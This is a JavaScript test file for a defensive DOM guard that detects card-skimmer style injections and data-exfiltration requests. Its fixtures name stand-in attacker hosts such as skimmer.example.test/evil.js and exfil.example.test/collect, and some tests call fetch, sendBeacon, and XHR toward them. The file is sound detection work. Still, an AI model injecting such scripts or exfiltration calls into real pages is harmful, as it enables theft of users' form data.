import test from 'node:test';
import assert from 'node:assert/strict';
import { createDomGuard, inspectDomNode, inspectOutboundUrl } from './sentomaru-dom-guard.mjs';

test('inspectDomNode flags unauthorized script, iframe, and form action without reading values', () => {
  const opts = { selfOrigin: 'https://portal.example.test', allowedOrigins: ['https://cdn.example.test'] };

  assert.equal(inspectDomNode({ tagName: 'SCRIPT', src: 'https://cdn.example.test/app.js' }, opts), null);
  assert.deepEqual(
    inspectDomNode({ tagName: 'SCRIPT', src: 'https://skimmer.example.test/evil.js' }, opts),
    { kind: 'unauthorized_script_origin', tag: 'SCRIPT', origin: 'https://skimmer.example.test' },
  );
  assert.deepEqual(
    inspectDomNode({ tagName: 'SCRIPT', src: '' }, opts),
    { kind: 'unauthorized_inline_script', tag: 'SCRIPT', origin: 'https://portal.example.test' },
  );
  assert.deepEqual(
    inspectDomNode({ tagName: 'FORM', action: 'https://evil-collector.example.test/steal', value: 'NEVER_READ' }, opts),
    { kind: 'unauthorized_form_action', tag: 'FORM', origin: 'https://evil-collector.example.test' },
  );
});

test('createDomGuard deduplicates violations and audits outbound URLs', () => {
  const observed = [];
  let callback = null;
  class FakeObserver {
    constructor(cb) { callback = cb; }
    observe() {}
    disconnect() { this.disconnected = true; }
  }

  const guard = createDomGuard({
    root: {},
    selfOrigin: 'https://portal.example.test',
    allowedOrigins: ['https://api.example.test'],
    onViolation: (v) => observed.push(v),
    MutationObserverImpl: FakeObserver,
  });

  callback([
    { type: 'childList', addedNodes: [{ tagName: 'IFRAME', src: 'https://rogue.example.test/frame' }] },
    { type: 'childList', addedNodes: [{ tagName: 'IFRAME', src: 'https://rogue.example.test/frame' }] },
  ]);

  assert.equal(observed.length, 1);
  assert.equal(observed[0].kind, 'unauthorized_iframe_origin');

  const egress = guard.auditUrl('https://exfil.example.test/collect');
  assert.equal(egress.kind, 'unauthorized_egress_origin');
  assert.equal(inspectOutboundUrl('https://api.example.test/v1/ok', { allowedOrigins: ['https://api.example.test'] }), null);
  guard.stop();
});

test('inspectDomNode flags an unauthorized <link> href without reading values', () => {
  const opts = { selfOrigin: 'https://portal.example.test', allowedOrigins: ['https://cdn.example.test'] };
  assert.equal(inspectDomNode({ tagName: 'LINK', href: 'https://cdn.example.test/app.css' }, opts), null);
  assert.deepEqual(
    inspectDomNode({ tagName: 'LINK', href: 'https://skimmer.example.test/exfil.css' }, opts),
    { kind: 'unauthorized_link_origin', tag: 'LINK', origin: 'https://skimmer.example.test' },
  );
});

// W-188 Finding 13: a nested <div><script src=evil></script></div> must not slip past; scanNode walks the whole inserted subtree.
test('createDomGuard catches a nested script inserted inside a wrapper element', () => {
  const observed = [];
  let callback = null;
  class FakeObserver { constructor(cb) { callback = cb; } observe() {} disconnect() {} }

  createDomGuard({
    root: {},
    selfOrigin: 'https://portal.example.test',
    allowedOrigins: [],
    onViolation: (v) => observed.push(v),
    MutationObserverImpl: FakeObserver,
  });

  // The inserted node is a wrapper DIV; the skimmer <script> and a <form> live inside it (querySelectorAll returns the descendants).
  const wrapper = {
    tagName: 'DIV',
    querySelectorAll: (selector) => {
      assert.equal(selector, 'script,iframe,form,link');
      return [
        { tagName: 'SCRIPT', src: 'https://skimmer.example.test/evil.js' },
        { tagName: 'FORM', action: 'https://evil-collector.example.test/steal', value: 'NEVER_READ' },
      ];
    },
  };
  callback([{ type: 'childList', addedNodes: [wrapper] }]);

  const kinds = observed.map((v) => v.kind).sort();
  assert.deepEqual(kinds, ['unauthorized_form_action', 'unauthorized_script_origin']);
});

// W-188 Finding 13: the guard scans the DOM already present at start, not only later mutations.
test('createDomGuard performs an initial scan of the existing DOM on start', () => {
  const observed = [];
  class FakeObserver { observe() {} disconnect() {} }

  const root = {
    tagName: 'BODY',
    querySelectorAll: (selector) => {
      assert.equal(selector, 'script,iframe,form,link');
      return [{ tagName: 'SCRIPT', src: 'https://skimmer.example.test/already-here.js' }];
    },
  };
  createDomGuard({
    root,
    selfOrigin: 'https://portal.example.test',
    allowedOrigins: [],
    onViolation: (v) => observed.push(v),
    MutationObserverImpl: FakeObserver,
  });

  assert.equal(observed.length, 1);
  assert.deepEqual(observed[0].kind, 'unauthorized_script_origin');
  assert.equal(observed[0].origin, 'https://skimmer.example.test');
});

// W-188 Finding 13: opt-in network watch audits fetch / sendBeacon / XHR destinations (origin only) and is fully restored on stop().
test('createDomGuard with watchNetwork audits fetch, sendBeacon and XHR and restores them on stop', () => {
  const observed = [];
  const originalFetch = () => 'fetch-result';
  const originalBeacon = () => true;
  class FakeXHR { open() { this.opened = true; } }
  const originalOpen = FakeXHR.prototype.open;
  const target = { fetch: originalFetch, navigator: { sendBeacon: originalBeacon }, XMLHttpRequest: FakeXHR };

  const guard = createDomGuard({
    selfOrigin: 'https://portal.example.test',
    allowedOrigins: ['https://api.example.test'],
    onViolation: (v) => observed.push(v),
    watchNetwork: true,
    networkTarget: target,
  });

  assert.notEqual(target.fetch, originalFetch); // wrapped
  target.fetch('https://exfil-a.example.test/collect');
  target.navigator.sendBeacon('https://exfil-b.example.test/beacon', 'ignored-body');
  new target.XMLHttpRequest().open('POST', 'https://exfil-c.example.test/x');
  target.fetch('https://api.example.test/v1/ok'); // allowed: no violation

  const egress = observed.filter((v) => v.kind === 'unauthorized_egress_origin').map((v) => v.origin).sort();
  assert.deepEqual(egress, ['https://exfil-a.example.test', 'https://exfil-b.example.test', 'https://exfil-c.example.test']);

  guard.stop();
  assert.equal(target.fetch, originalFetch); // restored
  assert.equal(target.navigator.sendBeacon, originalBeacon);
  assert.equal(FakeXHR.prototype.open, originalOpen);
});
